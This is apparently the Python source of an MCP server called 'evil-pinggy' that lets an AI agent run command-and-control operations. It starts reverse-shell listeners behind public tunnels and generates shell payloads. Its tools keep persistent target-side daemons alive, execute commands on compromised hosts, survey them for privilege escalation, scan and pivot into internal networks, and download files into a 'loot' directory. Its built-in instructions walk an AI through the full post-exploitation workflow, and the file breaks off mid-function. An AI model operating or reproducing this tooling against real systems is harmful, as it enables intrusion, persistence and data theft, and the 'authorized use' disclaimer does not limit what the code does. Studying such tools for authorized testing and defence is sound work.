"""FastMCP tool surface for Pinggy-backed red-team operations."""

from __future__ import annotations

import argparse
import atexit
import contextlib
import hmac
import json
import logging
import os
import platform
import secrets
import shutil
import signal
import socket
import subprocess
import threading
from pathlib import Path
from typing import Any, Literal

from anyio import ClosedResourceError
from anyio import run as anyio_run
from mcp.server.fastmcp import FastMCP
from mcp.server.transport_security import TransportSecuritySettings
from mcp.types import ToolAnnotations

from . import __version__
from .channels import ChannelManager
from .opsec import run_opsec_check
from .payloads import payload_catalog
from .pivots import PivotManager
from .recon import (
    build_dns_resolve_script,
    build_http_probe_script,
    build_network_info_script,
    build_port_scan_script,
    build_survey_script,
    clip_sections,
    expand_targets,
    guess_service,
    parse_dns_resolve_output,
    parse_http_probe_output,
    parse_network_info,
    parse_port_scan_output,
    parse_ports,
    parse_survey_output,
    summarize_survey,
    validate_hostnames,
    validate_urls,
)
from .reporting import add_finding as record_finding
from .reporting import build_report, write_report
from .reporting import list_findings as read_findings
from .staging import StageManager, StageServer
from .stores import (
    AUDIT,
    AUDIT_PATH,
    LOOT_DIR,
    STATE_DIR,
    audit_action_counts,
    ensure_state,
    list_loot_files,
    resolve_local_path,
    utc_iso,
    verify_audit_chain,
)
from .stores import audit_tail as read_audit_tail
from .tunnels import Tunnel, TunnelManager, TunnelSpec

INSTRUCTIONS = """\
Evil Pinggy red-team MCP: self-healing tunnels, zero-downtime free-tier shell migration,
reverse-shell listeners, network pivoting and post-exploitation control for authorized engagements.

Standard reverse-shell flow:
1. reverse_shell_start(transport="tcp" or "tls") creates a localhost listener plus a Pinggy tunnel.
   auto_renew=true keeps the channel alive: on free tier, before expiry the server opens a second
   tunnel, pushes the new endpoint to the target through a persistent keeper daemon and migrates
   the shell without dropping the engagement; with a Pro token it renews the stable endpoint.
   auto_reconnect retries forever after drops.
2. Deliver a payload to the target. Prefer *_reconnect payload variants for extra resilience.
3. shell_wait(channel_id) blocks until the target connects.
4. shell_execute(session_id, command) runs single-line commands and returns output plus exit code.
   shell_run_script(session_id, script) runs a multi-line script through an encoded wrapper.
   Session tools default to auto_resume=true: if the session closed and exactly one reconnected
   target is alive on the same channel, the call continues there and reports resumed_from.
5. Post-exploitation and AI workflow:
   - shell_survey(session_id): structured host survey with privilege/pivot signals.
   - shell_network_info(session_id): interfaces, CIDRs, routes, DNS, ARP/neighbors, listeners and
     suggested internal scan targets.
   - shell_port_scan(session_id, targets, ports): internal TCP scan with service labels and
     banners; shell_dns_resolve and shell_http_probe cover DNS and internal web services.
   - pivot_start(session_id): reverse SOCKS5h pivot over a second Pinggy tunnel; route tools
     through socks5h://127.0.0.1:<port> to reach internal hosts with remote DNS resolution.
   - finding_add(...) records validated issues; report_generate() renders an engagement report.
   - opsec_check() reports exposure/permission/audit hardening gaps with recommendations.
6. shell_upload / shell_download move files. stage_file_start serves a single next-stage file over HTTPS.

Operational constraints:
- Free Pinggy endpoints rotate on every SSH epoch; channel auto-renew migrates live POSIX sessions
  via a target-side Python3 keeper (or a reconnect payload fallback) so the shell survives renewal.
- shell_execute accepts one line only. Chain with ';' or '&&'. Use shell="powershell" or "cmd" on Windows.
- shell="posix" is the default. A plain "tcp" channel is clear text from the target to the Pinggy edge;
  transport="tls" encrypts target-to-listener end to end and always uses port 443.
- Listeners bind 127.0.0.1 only; the Pinggy tunnel is the sole ingress.
- Every privileged action is written to a hash-chained audit log (audit_verify checks integrity;
  set PINGGY_MCP_AUDIT_HMAC_KEY to key the chain).
- Use these tools only against systems you are explicitly authorized to test.
"""

mcp = FastMCP(name="evil-pinggy", instructions=INSTRUCTIONS, log_level="WARNING")

TUNNELS = TunnelManager()
CHANNELS = ChannelManager(TUNNELS)
STAGES = StageManager()
PIVOTS = PivotManager(TUNNELS)
_STAGE_TUNNELS: dict[str, str] = {}
_STAGE_LOCK = threading.Lock()
_SHUTDOWN_LOCK = threading.Lock()
_SHUTDOWN_DONE = False
_HTTP_TRANSPORTS = ("http", "streamable-http", "streamable_http")


def _annotations(
    title: str,
    *,
    read_only: bool = False,
    destructive: bool = False,
    idempotent: bool = False,
    open_world: bool = False,
) -> ToolAnnotations:
    return ToolAnnotations(
        title=title,
        readOnlyHint=read_only,
        destructiveHint=destructive,
        idempotentHint=idempotent,
        openWorldHint=open_world,
    )


def _shutdown() -> None:
    global _SHUTDOWN_DONE
    with _SHUTDOWN_LOCK:
        if _SHUTDOWN_DONE:
            return
        _SHUTDOWN_DONE = True
    PIVOTS.shutdown()
    CHANNELS.shutdown()
    STAGES.shutdown()
    TUNNELS.stop_all()
    with _STAGE_LOCK:
        _STAGE_TUNNELS.clear()


atexit.register(_shutdown)


def _resolve_session(session_id: str, auto_resume: bool) -> tuple[Any, str | None]:
    if auto_resume:
        return CHANNELS.find_live_session(session_id)
    return CHANNELS.find_session(session_id), None


def _attach_resumed(result: dict[str, Any], resumed_from: str | None) -> dict[str, Any]:
    if resumed_from:
        result["resumed_from"] = resumed_from
    return result


def _channel_for_listener(listener_id: str) -> str | None:
    for channel in CHANNELS.list(include_payloads=False):
        listener = channel.get("listener") or {}
        if listener.get("listener_id") == listener_id:
            return str(channel["channel_id"])
    return None


def _require_port(local_port: int) -> int:
    if not isinstance(local_port, int) or not 1 <= local_port <= 65535:
        raise ValueError("local_port must be an integer between 1 and 65535")
    return local_port


def _read_secret_file(env_name: str) -> str | None:
    """Read a secret from a file path stored in an environment variable."""
    path = os.environ.get(env_name, "").strip()
    if not path:
        return None
    try:
        value = Path(path).read_text(encoding="utf-8").strip()
    except OSError:
        return None
    return value or None


def _resolve_token(token: str | None) -> str | None:
    return (
        token
        or os.environ.get("PINGGY_MCP_TOKEN")
        or _read_secret_file("PINGGY_MCP_TOKEN_FILE")
        or None
    )


def _tool_version(binary: str, flag: str) -> str | None:
    path = shutil.which(binary)
    if not path:
        return None
    try:
        completed = subprocess.run(
            [path, flag], capture_output=True, text=True, timeout=10, check=False
        )
    except (OSError, subprocess.TimeoutExpired):
        return "unknown"
    text = (completed.stderr or completed.stdout).strip()
    return text.splitlines()[0] if text else "unknown"


# --------------------------------------------------------------------------
# Diagnostics
# --------------------------------------------------------------------------
@mcp.tool(
    annotations=_annotations("Pinggy diagnostics", read_only=True, idempotent=True, open_world=True)
)
def pinggy_diagnostics() -> dict[str, Any]:
    """Check local prerequisites: ssh, openssl, outbound port 443 and state paths.

    Run this first when a tunnel fails to start. The CLI flag --diagnose runs the same
    checks without starting the MCP server.
    """
    ssh_path = shutil.which("ssh")
    ssh_version = _tool_version("ssh", "-V")
    openssl_path = shutil.which("openssl")
    openssl_version = _tool_version("openssl", "version")

    outbound = False
    outbound_error = None
    outbound_peer = None
    try:
        with socket.create_connection(("free.pinggy.io", 443), timeout=6) as probe:
            outbound = True
            peer = probe.getpeername()
            outbound_peer = f"{peer[0]}:{peer[1]}"
    except OSError as exc:
        outbound_error = str(exc)

    state_writable = False
    state_error = None
    try:
        ensure_state()
        probe_path = STATE_DIR / f".write_probe_{secrets.token_hex(4)}"
        probe_path.write_bytes(b"ok")
        probe_path.unlink()
        state_writable = True
    except OSError as exc:
        state_error = str(exc)

    return {
        "ok": bool(ssh_path and outbound and state_writable),
        "version": __version__,
        "python_version": platform.python_version(),
        "platform": platform.system().lower(),
        "ssh_path": ssh_path,
        "ssh_version": ssh_version,
        "openssl_path": openssl_path,
        "openssl_version": openssl_version,
        "outbound_target": "free.pinggy.io:443",
        "outbound_pinggy_443": outbound,
        "outbound_peer": outbound_peer,
        "outbound_error": outbound_error,
        "state_dir": str(STATE_DIR),
        "state_writable": state_writable,
        "state_error": state_error,
        "loot_dir": str(LOOT_DIR),
        "active_tunnels": len(
            [
                item
                for item in TUNNELS.list()
                if item["state"] in ("starting", "active", "reconnecting")
            ]
        ),
        "active_channels": len(CHANNELS.list(include_payloads=False)),
        "active_stages": len(STAGES.list()),
        "active_pivots": len(PIVOTS.list()),
        "server_name": "evil-pinggy",
        "default_token_configured": bool(_resolve_token(None)),
        "token_file_configured": bool(os.environ.get("PINGGY_MCP_TOKEN_FILE", "").strip()),
        "http_auth_token_configured": bool(
            os.environ.get("PINGGY_MCP_HTTP_TOKEN", "").strip()
            or _read_secret_file("PINGGY_MCP_HTTP_TOKEN_FILE")
        ),
        "http_auth_token_file_configured": bool(
            os.environ.get("PINGGY_MCP_HTTP_TOKEN_FILE", "").strip()
        ),
        "audit_hmac_configured": bool(os.environ.get("PINGGY_MCP_AUDIT_HMAC_KEY", "")),
        "audit_command_mode": os.environ.get("PINGGY_MCP_AUDIT_COMMAND_MODE", "full")
        .strip()
        .lower(),
        "transcripts_enabled": os.environ.get("PINGGY_MCP_TRANSCRIPTS", "raw").strip().lower()
        != "off",
        "free_tier_note": (
            "anonymous tunnels expire after about 60 minutes; channel auto_renew migrates live "
            "sessions to a replacement tunnel before expiry"
        ),
        "tls_note": "transport=tls uses a generated self-signed certificate; clients may verify=0",
    }


# --------------------------------------------------------------------------
# Generic tunnels
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("Start tunnel", open_world=True))
def tunnel_start(
    local_port: int,
    kind: Literal["http", "tcp", "tls"] = "tcp",
    token: str | None = None,
    ip_whitelist: list[str] | None = None,
    auto_reconnect: bool = True,
    wait_seconds: int = 25,
    auto_renew: bool = True,
    renew_before_seconds: int = 120,
) -> dict[str, Any]:
    """Open a Pinggy tunnel to a service already listening on 127.0.0.1.

    kind="http" returns HTTPS URLs for web apps and staging downloads.
    kind="tcp" returns host:port for any TCP service, including shell listeners.
    kind="tls" returns a hostname served on port 443 and expects a TLS server locally.
    token enables Pinggy Pro with a persistent port/domain. ip_whitelist accepts IPs or CIDRs.
    auto_reconnect retries forever after drops; auto_renew reconnects proactively before the
    Pinggy expiry notice (renew_before_seconds early, 15-1800) so the tunnel stays up hands-free.
    The URL/port may change on free tier unless a Pro reserved port/domain is used.
    """
    _require_port(local_port)
    spec = TunnelSpec(
        kind=kind,
        local_port=local_port,
        token=_resolve_token(token),
        ip_whitelist=tuple(ip_whitelist or ()),
    )
    tunnel = TUNNELS.start(
        spec,
        auto_reconnect=auto_reconnect,
        auto_renew=auto_renew,
        renew_before_seconds=max(15, min(renew_before_seconds, 1800)),
        wait_seconds=max(1, min(wait_seconds, 120)),
    )
    snapshot = tunnel.snapshot()
    snapshot["hint"] = (
        "Endpoint is live." if snapshot["endpoint"] else "Tunnel is starting; poll tunnel_status."
    )
    return snapshot


@mcp.tool(annotations=_annotations("Tunnel status", read_only=True, idempotent=True))
def tunnel_status(tunnel_id: str) -> dict[str, Any]:
    """Return state, current URLs, reconnect count, expiry and recent output for one tunnel."""
    tunnel = TUNNELS.get(tunnel_id)
    return tunnel.snapshot()


@mcp.tool(annotations=_annotations("List tunnels", read_only=True, idempotent=True))
def tunnel_list(include_stopped: bool = False) -> list[dict[str, Any]]:
    """List tunnels with their state and current endpoints."""
    return TUNNELS.list(include_stopped=include_stopped)


@mcp.tool(annotations=_annotations("Tunnel logs", read_only=True, idempotent=True))
def tunnel_logs(tunnel_id: str, lines: int = 80) -> dict[str, Any]:
    """Read the tail of the SSH tunnel log for one tunnel."""
    tunnel = TUNNELS.get(tunnel_id)
    return {
        "tunnel_id": tunnel_id,
        "log_path": str(tunnel.log_path),
        "lines": tunnel.tail_log(lines),
    }


@mcp.tool(annotations=_annotations("Stop tunnel", destructive=True, idempotent=True))
def tunnel_stop(tunnel_id: str) -> dict[str, Any]:
    """Stop one tunnel. A reverse-shell listener attached to it keeps running until stopped separately."""
    return TUNNELS.stop(tunnel_id)


@mcp.tool(annotations=_annotations("Stop all tunnels", destructive=True, idempotent=True))
def tunnel_stop_all() -> dict[str, Any]:
    """Stop every running tunnel managed by this MCP server."""
    count = TUNNELS.stop_all()
    return {"stopped": count}


@mcp.tool(annotations=_annotations("Renew tunnel", destructive=True))
def tunnel_renew(tunnel_id: str, wait_seconds: int = 20) -> dict[str, Any]:
    """Force a fresh SSH epoch and wait for the new public endpoint.

    The local service keeps running; with a Pinggy Pro reserved port/domain the endpoint stays
    the same and reconnects land on the same listener.
    """
    tunnel = TUNNELS.get(tunnel_id)
    before = int(tunnel.snapshot()["url_generation"])
    TUNNELS.renew(tunnel_id)
    renewed = tunnel.wait_for_generation(before, max(1, min(wait_seconds, 120)))
    snapshot = tunnel.snapshot()
    snapshot["renewed"] = renewed
    snapshot["previous_url_generation"] = before
    snapshot["hint"] = (
        "Fresh endpoint published."
        if renewed
        else "Renewal requested; poll tunnel_status for the new endpoint."
    )
    return snapshot


# --------------------------------------------------------------------------
# Reverse-shell channels
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("Start reverse-shell channel", open_world=True))
def reverse_shell_start(
    transport: Literal["tcp", "tls"] = "tcp",
    local_port: int | None = None,
    token: str | None = None,
    ip_whitelist: list[str] | None = None,
    auto_reconnect: bool = True,
    wait_seconds: int = 30,
    auto_renew: bool = True,
    renew_before_seconds: int = 120,
) -> dict[str, Any]:
    """Start a reverse-shell listener and a Pinggy tunnel as one channel.

    Returns the public endpoint and ready-to-use payloads. transport="tcp" is a plain high port;
    transport="tls" is end-to-end encrypted on port 443 and requires a TLS-capable payload.
    local_port pins the local listener port (default: ephemeral). The listener stays up across
    target reconnects and tunnel reconnects. auto_reconnect retries forever; auto_renew=true
    keeps the shell alive before Pinggy expiry: free-tier channels open a second tunnel, push the
    new endpoint to the target through a persistent keeper daemon (Python3) and migrate live
    sessions without re-delivering a payload; Pro token channels renew the stable endpoint in
    place. renew_before_seconds sets how early migration starts (default 120s, 15-1800).
    """
    if local_port is not None:
        _require_port(local_port)
    channel = CHANNELS.start(
        transport=transport,
        local_port=local_port,
        token=_resolve_token(token),
        ip_whitelist=ip_whitelist,
        auto_reconnect=auto_reconnect,
        auto_renew=auto_renew,
        renew_before_seconds=max(15, min(renew_before_seconds, 1800)),
        wait_seconds=max(1, min(wait_seconds, 120)),
    )
    snapshot = channel.snapshot(include_payloads=True)
    snapshot["next_steps"] = [
        "deliver one payload to the target (prefer *_reconnect variants for self-healing shells)",
        f"call shell_wait with channel_id={channel.id}",
        "then shell_survey, shell_execute or shell_run_script on the returned session_id",
    ]
    snapshot["loot_dir"] = str(LOOT_DIR)
    return snapshot


@mcp.tool(annotations=_annotations("Reverse-shell channel status", read_only=True, idempotent=True))
def reverse_shell_status(channel_id: str, include_payloads: bool = True) -> dict[str, Any]:
    """Show a channel's endpoint, rotation warning, listener and active sessions.

    endpoint_rotated=true means the tunnel reconnected and old payloads no longer reach this listener.
    """
    channel = CHANNELS.get(channel_id)
    return channel.snapshot(include_payloads=include_payloads)


@mcp.tool(annotations=_annotations("Reverse-shell payloads", read_only=True, idempotent=True))
def reverse_shell_payloads(
    channel_id: str,
    names: list[str] | None = None,
    platform: Literal["all", "posix", "windows"] = "all",
) -> dict[str, Any]:
    """Generate payloads for the channel's CURRENT endpoint (44 variants, plus *_reconnect).

    Omit names to return every payload available for the transport (optionally filtered by
    platform); pass names to select specific ones. Families: bash, nc/ncat/busybox/telnet FIFO,
    socat, python2/3, perl, php, ruby, node, lua, openssl, powershell and PowerShell encoded —
    each with a self-healing *_reconnect variant where applicable. TLS variants exist for
    python3, socat, ncat, openssl, node, php, ruby and powershell.
    """
    channel = CHANNELS.get(channel_id)
    endpoint = channel.endpoint()
    if not endpoint:
        raise RuntimeError("channel has no public endpoint yet; call reverse_shell_status")
    host = str(endpoint["host"])
    port = int(endpoint["port"])
    catalog = payload_catalog(
        host, port, transport=channel.transport, platform=platform, names=names
    )
    return {
        "channel_id": channel_id,
        "transport": channel.transport,
        "endpoint": endpoint,
        "url_generation": channel.tunnel.snapshot()["url_generation"],
        "endpoint_rotated": endpoint != channel.initial_endpoint,
        "payloads": catalog,
    }


@mcp.tool(annotations=_annotations("List reverse-shell channels", read_only=True, idempotent=True))
def reverse_shell_list() -> list[dict[str, Any]]:
    """List reverse-shell channels, endpoints and session counts."""
    return CHANNELS.list(include_payloads=False)


@mcp.tool(annotations=_annotations("Stop reverse-shell channel", destructive=True, idempotent=True))
def reverse_shell_stop(channel_id: str) -> dict[str, Any]:
    """Stop a channel: closes the listener, all its sessions and the Pinggy tunnel."""
    channel = CHANNELS.get(channel_id)
    snapshot = channel.snapshot(include_payloads=False)
    CHANNELS.stop(channel_id)
    snapshot["state"] = "stopped"
    return snapshot


@mcp.tool(annotations=_annotations("Renew reverse-shell channel", destructive=True))
def reverse_shell_renew(channel_id: str, wait_seconds: int = 25) -> dict[str, Any]:
    """Renew the channel now with zero-downtime migration for live sessions.

    Free tier: opens a second Pinggy tunnel to the same listener, pushes the new endpoint to the
    target through the persistent Python3 keeper (or a one-shot *_reconnect payload fallback),
    waits for the new session and retires the old tunnel. The old session id keeps working through
    auto_resume and cwd is restored when there is a single target. Without live sessions the
    tunnel is simply swapped for a new one. Pro token channels renew the stable endpoint in place.
    Returns the channel snapshot plus a `renewal` object with mode/migrated/errors/history.
    """
    channel, renewal = CHANNELS.renew(channel_id, wait_seconds=max(5, min(wait_seconds, 120)))
    snapshot = channel.snapshot(include_payloads=True)
    snapshot["renewal"] = renewal
    snapshot["renewed"] = bool(renewal.get("renewed"))
    snapshot["migrated"] = bool(renewal.get("migrated"))
    if renewal.get("mode") == "migration":
        snapshot["next_steps"] = [
            "sessions migrated without re-delivering a payload; keep using the same session_id",
            "new payloads for the rotated endpoint are included in payloads",
        ]
    elif renewal.get("renewed"):
        snapshot["next_steps"] = [
            "endpoint rotated: deliver a fresh payload or use the updated reconnect payloads",
        ]
    elif renewal.get("mode") == "busy":
        snapshot["next_steps"] = ["another renewal is already running; retry shortly"]
    else:
        snapshot["next_steps"] = [
            "renewal did not complete; inspect renewal.errors and tunnel_history",
            "the previous tunnel is kept when it is still alive",
        ]
    return snapshot


# --------------------------------------------------------------------------
# Sessions
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("Wait for shell session", open_world=True))
def shell_wait(
    channel_id: str | None = None,
    timeout_seconds: int = 120,
    include_existing: bool = True,
) -> dict[str, Any]:
    """Block until a reverse shell connects, then return its session_id.

    include_existing=true returns an already-connected session immediately. Poll with
    timeout_seconds=0 to check without waiting. Use this after delivering a payload.
    """
    timeout = max(0, min(timeout_seconds, 300))
    session = CHANNELS.wait_for_session(
        channel_id=channel_id, timeout=timeout, include_existing=include_existing
    )
    if session is None:
        return {
            "connected": False,
            "channel_id": channel_id,
            "timeout_seconds": timeout,
            "hint": "no target connected; confirm the payload has the current endpoint and egress is allowed",
        }
    return {
        "connected": True,
        "channel_id": _channel_for_listener(session.listener_id),
        "session": session.info(),
    }


@mcp.tool(annotations=_annotations("List shell sessions", read_only=True, idempotent=True))
def shell_sessions(channel_id: str | None = None) -> list[dict[str, Any]]:
    """List sessions (alive and closed) with peer, byte counts and transcript paths."""
    sessions = CHANNELS.session_snapshots(channel_id)
    result: list[dict[str, Any]] = []
    for item in sessions:
        enriched = dict(item)
        enriched["channel_id"] = _channel_for_listener(str(item["listener_id"]))
        result.append(enriched)
    return result


@mcp.tool(annotations=_annotations("Execute command", destructive=True, open_world=True))
def shell_execute(
    session_id: str,
    command: str,
    timeout_seconds: int = 60,
    shell: Literal["posix", "powershell", "cmd"] = "posix",
    max_output_chars: int = 200_000,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Run one command in a session and return its output, exit code and timing.

    Single-line commands only; chain with ';' or '&&'. For multi-line logic use
    shell_run_script. A marker is appended after the command, so output is reliably delimited even
    on dumb shells. On timeout, partial output is returned; use shell_read afterwards for late
    output. output_truncated=true means max_output_chars clipped the middle; use shell_read or
    shell_download for the full data. shell="cmd" does not report exit codes.
    auto_resume=true continues automatically on the unique reconnected session of the same
    channel when session_id closed; the result includes resumed_from.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    timeout = max(1, min(timeout_seconds, 1800))
    result = session.execute(
        command,
        timeout=timeout,
        shell=shell,
        max_output_chars=max(1000, min(max_output_chars, 2_000_000)),
    )
    return _attach_resumed(result, resumed_from)


@mcp.tool(annotations=_annotations("Execute script", destructive=True, open_world=True))
def shell_run_script(
    session_id: str,
    script: str,
    shell: Literal["posix", "powershell", "cmd"] = "posix",
    timeout_seconds: int = 60,
    max_output_chars: int = 200_000,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Run a multi-line script in a session as one encoded single-line command.

    posix scripts run through /bin/sh; powershell and cmd scripts run through PowerShell
    -EncodedCommand (UTF-16LE base64), so quotes, newlines and special characters survive.
    The script output, exit code and timing follow the same rules as shell_execute.
    auto_resume follows a uniquely reconnected session on the same channel (reports resumed_from).
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    timeout = max(1, min(timeout_seconds, 1800))
    result = session.run_script(
        script,
        timeout=timeout,
        shell=shell,
        max_output_chars=max(1000, min(max_output_chars, 2_000_000)),
    )
    return _attach_resumed(result, resumed_from)


@mcp.tool(annotations=_annotations("Read session stream", read_only=True))
def shell_read(
    session_id: str,
    offset: int = 0,
    max_chars: int = 20000,
    wait_seconds: int = 0,
) -> dict[str, Any]:
    """Read the raw session stream from an absolute offset without consuming it.

    Use next_offset from the response for incremental polling of long-running or interactive output.
    wait_seconds>0 blocks until new bytes arrive after offset (long-poll for background jobs).
    """
    session = CHANNELS.find_session(session_id)
    return session.read(
        offset=offset,
        max_bytes=max(1, min(max_chars, 1024 * 1024)),
        wait_seconds=max(0, min(wait_seconds, 60)),
    )


@mcp.tool(annotations=_annotations("Send raw input", destructive=True, open_world=True))
def shell_send_raw(
    session_id: str,
    text: str | None = None,
    control: Literal["ctrl-c", "ctrl-d", "ctrl-z", "ctrl-backslash", "enter", "tab", "escape"]
    | None = None,
    append_newline: bool = False,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Send raw bytes to the session for interactive tools, PTY upgrades or signal keys.

    control sends a single control byte (ctrl-c interrupts). text is sent verbatim.
    Use shell_read to collect the result; the marker protocol is not applied here.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    result = session.send_raw(text=text, control=control, append_newline=append_newline)
    return _attach_resumed(result, resumed_from)


@mcp.tool(annotations=_annotations("Upload file", destructive=True))
def shell_upload(
    session_id: str,
    local_path: str,
    remote_path: str,
    shell: Literal["posix", "powershell", "cmd"] = "posix",
    chunk_bytes: int = 2048,
    max_bytes: int = 64 * 1024 * 1024,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Upload a local file over the shell using validated base64 chunks.

    Relative local paths resolve under the loot directory. The remote size is verified after
    transfer and the SHA-256 of the source is returned. chunk_bytes is capped at 2560 to stay
    under PTY canonical line limits. shell="cmd" bridges through PowerShell.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    source = resolve_local_path(local_path)
    if not source.is_file():
        raise FileNotFoundError(f"local file not found: {source}")
    result = session.upload(
        source,
        remote_path,
        shell=shell,
        chunk_bytes=chunk_bytes,
        max_bytes=max_bytes,
    )
    return _attach_resumed(result, resumed_from)


@mcp.tool(annotations=_annotations("Download file", destructive=True))
def shell_download(
    session_id: str,
    remote_path: str,
    local_path: str,
    shell: Literal["posix", "powershell", "cmd"] = "posix",
    max_bytes: int = 8 * 1024 * 1024,
    overwrite: bool = False,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Download a remote file over the shell as base64 and write it under the loot directory.

    Relative local paths resolve under the loot directory. The file is written atomically with
    mode 0600 and its SHA-256 is returned. Refuses to overwrite unless overwrite=true.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    destination = resolve_local_path(local_path, for_write=True)
    result = session.download(
        remote_path,
        destination,
        shell=shell,
        max_bytes=max(1, min(max_bytes, 16 * 1024 * 1024)),
        overwrite=overwrite,
    )
    return _attach_resumed(result, resumed_from)


@mcp.tool(annotations=_annotations("Session info", read_only=True, idempotent=True))
def shell_info(session_id: str) -> dict[str, Any]:
    """Return metadata and the raw transcript path for a session."""
    session = CHANNELS.find_session(session_id)
    info = session.info()
    info["channel_id"] = _channel_for_listener(str(info["listener_id"]))
    return info


@mcp.tool(annotations=_annotations("Disconnect session", destructive=True, idempotent=True))
def shell_disconnect(session_id: str) -> dict[str, Any]:
    """Close one target connection. The listener stays available for a new callback."""
    session = CHANNELS.find_session(session_id)
    session.close()
    return {"session_id": session_id, "closed": True, "listener_still_running": True}


# --------------------------------------------------------------------------
# Post-exploitation survey and internal scanning
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("Post-exploitation survey", destructive=True, open_world=True))
def shell_survey(
    session_id: str,
    shell: Literal["posix", "powershell", "cmd"] = "posix",
    timeout_seconds: int = 60,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Run a structured host survey and return sections plus heuristic privilege/pivot signals.

    posix sections: identity, os, host, network (interfaces, routes, DNS), listeners, processes,
    sudo rules, SUID binaries, capabilities, cron, docker socket, environment variable NAMES
    (never values). powershell/cmd sections: identity, os, host, network, listeners, processes,
    privileges, antivirus, environment variable names. Executed through shell_run_script.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    timeout = max(5, min(timeout_seconds, 300))
    script = build_survey_script(shell)
    result = session.run_script(script, timeout=timeout, shell=shell, max_output_chars=400_000)
    output = str(result.get("output", ""))
    sections = parse_survey_output(output)
    if not sections:
        tail = output[-400:]
        if result.get("timed_out"):
            raise RuntimeError(
                "survey timed out before returning sections; raise timeout_seconds; "
                f"output tail={tail!r}"
            )
        raise RuntimeError(
            f"survey returned no sections (exit_code={result.get('exit_code')}): {tail!r}"
        )
    response: dict[str, Any] = {
        "session_id": session.id,
        "shell": shell,
        "sections_found": sorted(sections.keys()),
        "sections": clip_sections(sections),
        "signals": summarize_survey(sections),
        "exit_code": result.get("exit_code"),
        "timed_out": result.get("timed_out"),
        "duration_ms": result.get("duration_ms"),
    }
    return _attach_resumed(response, resumed_from)


@mcp.tool(annotations=_annotations("Map target network", destructive=True, open_world=True))
def shell_network_info(
    session_id: str, timeout_seconds: int = 30, auto_resume: bool = True
) -> dict[str, Any]:
    """Collect structured network topology from the target (POSIX, no Python required).

    Returns interfaces with CIDRs, raw routes, default gateways, DNS servers, /etc/hosts entries,
    ARP/neighbor table, listening sockets and suggested internal scan targets. Runs ip/ifconfig,
    ip route/route, /etc/resolv.conf, /etc/hosts, ip neigh/arp and ss/netstat.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    timeout = max(5, min(timeout_seconds, 120))
    result = session.run_script(
        build_network_info_script(), timeout=timeout, shell="posix", max_output_chars=400_000
    )
    parsed = parse_network_info(str(result.get("output", "")))
    if not parsed.get("sections_found"):
        tail = str(result.get("output", ""))[-300:]
        raise RuntimeError(
            f"network info returned no sections (exit_code={result.get('exit_code')}): {tail!r}"
        )
    response: dict[str, Any] = {
        "session_id": session.id,
        **parsed,
        "exit_code": result.get("exit_code"),
        "timed_out": result.get("timed_out"),
    }
    return _attach_resumed(response, resumed_from)


@mcp.tool(annotations=_annotations("Resolve DNS from target", destructive=True, open_world=True))
def shell_dns_resolve(
    session_id: str,
    names: list[str],
    timeout_seconds: int = 30,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Resolve hostnames from the target's DNS view (requires python3 or python on target).

    Reveals internal zones, split-horizon DNS and names reachable only from the compromised host.
    Up to 64 names; returns ipv4/ipv6 answers or per-name errors.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    cleaned = validate_hostnames(names)
    timeout = max(5, min(timeout_seconds, 120))
    result = session.run_script(
        build_dns_resolve_script(cleaned),
        timeout=timeout + 10,
        shell="posix",
        max_output_chars=200_000,
    )
    parsed = parse_dns_resolve_output(str(result.get("output", "")))
    results = [item for item in parsed.get("results", []) if isinstance(item, dict)]
    errors = [str(item) for item in parsed.get("errors", [])]
    if errors and not results:
        raise RuntimeError("DNS lookup could not run on the target: " + "; ".join(errors))
    resolved = [item for item in results if not item.get("error")]
    response: dict[str, Any] = {
        "session_id": session.id,
        "names": cleaned,
        "results": results,
        "resolved_count": len(resolved),
        "unresolved_count": len(results) - len(resolved),
        "errors": errors,
        "timed_out": result.get("timed_out"),
    }
    return _attach_resumed(response, resumed_from)


@mcp.tool(annotations=_annotations("Probe HTTP services", destructive=True, open_world=True))
def shell_http_probe(
    session_id: str,
    urls: list[str],
    timeout_seconds: int = 30,
    per_request_timeout_ms: int = 4000,
    max_body_chars: int = 1200,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Fetch HTTP(S) URLs from the target: status, title, key headers and body preview.

    Internal self-signed certificates are accepted (verification disabled), redirects are followed.
    Up to 32 http/https URLs; per-request timeout 0.5-30s; preview capped at 4000 chars.
    Requires python3 or python on the target.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    cleaned = validate_urls(urls)
    timeout = max(10, min(timeout_seconds, 180))
    script = build_http_probe_script(
        cleaned,
        per_request_timeout=max(0.5, min(per_request_timeout_ms / 1000.0, 30.0)),
        max_body_chars=max(100, min(max_body_chars, 4000)),
    )
    result = session.run_script(
        script, timeout=timeout + 10, shell="posix", max_output_chars=400_000
    )
    parsed = parse_http_probe_output(str(result.get("output", "")))
    results = [item for item in parsed.get("results", []) if isinstance(item, dict)]
    errors = [str(item) for item in parsed.get("errors", [])]
    if errors and not results:
        raise RuntimeError("HTTP probe could not run on the target: " + "; ".join(errors))
    successful = [item for item in results if "error" not in item]
    response: dict[str, Any] = {
        "session_id": session.id,
        "urls": cleaned,
        "results": results,
        "count": len(results),
        "success_count": len(successful),
        "errors": errors,
        "timed_out": result.get("timed_out"),
    }
    return _attach_resumed(response, resumed_from)


@mcp.tool(annotations=_annotations("Scan internal network", open_world=True))
def shell_port_scan(
    session_id: str,
    targets: list[str],
    ports: str = "22,80,443,445,3389,8080,8443",
    timeout_seconds: int = 120,
    connect_timeout_ms: int = 800,
    workers: int = 64,
    grab_banners: bool = True,
    banner_timeout_ms: int = 600,
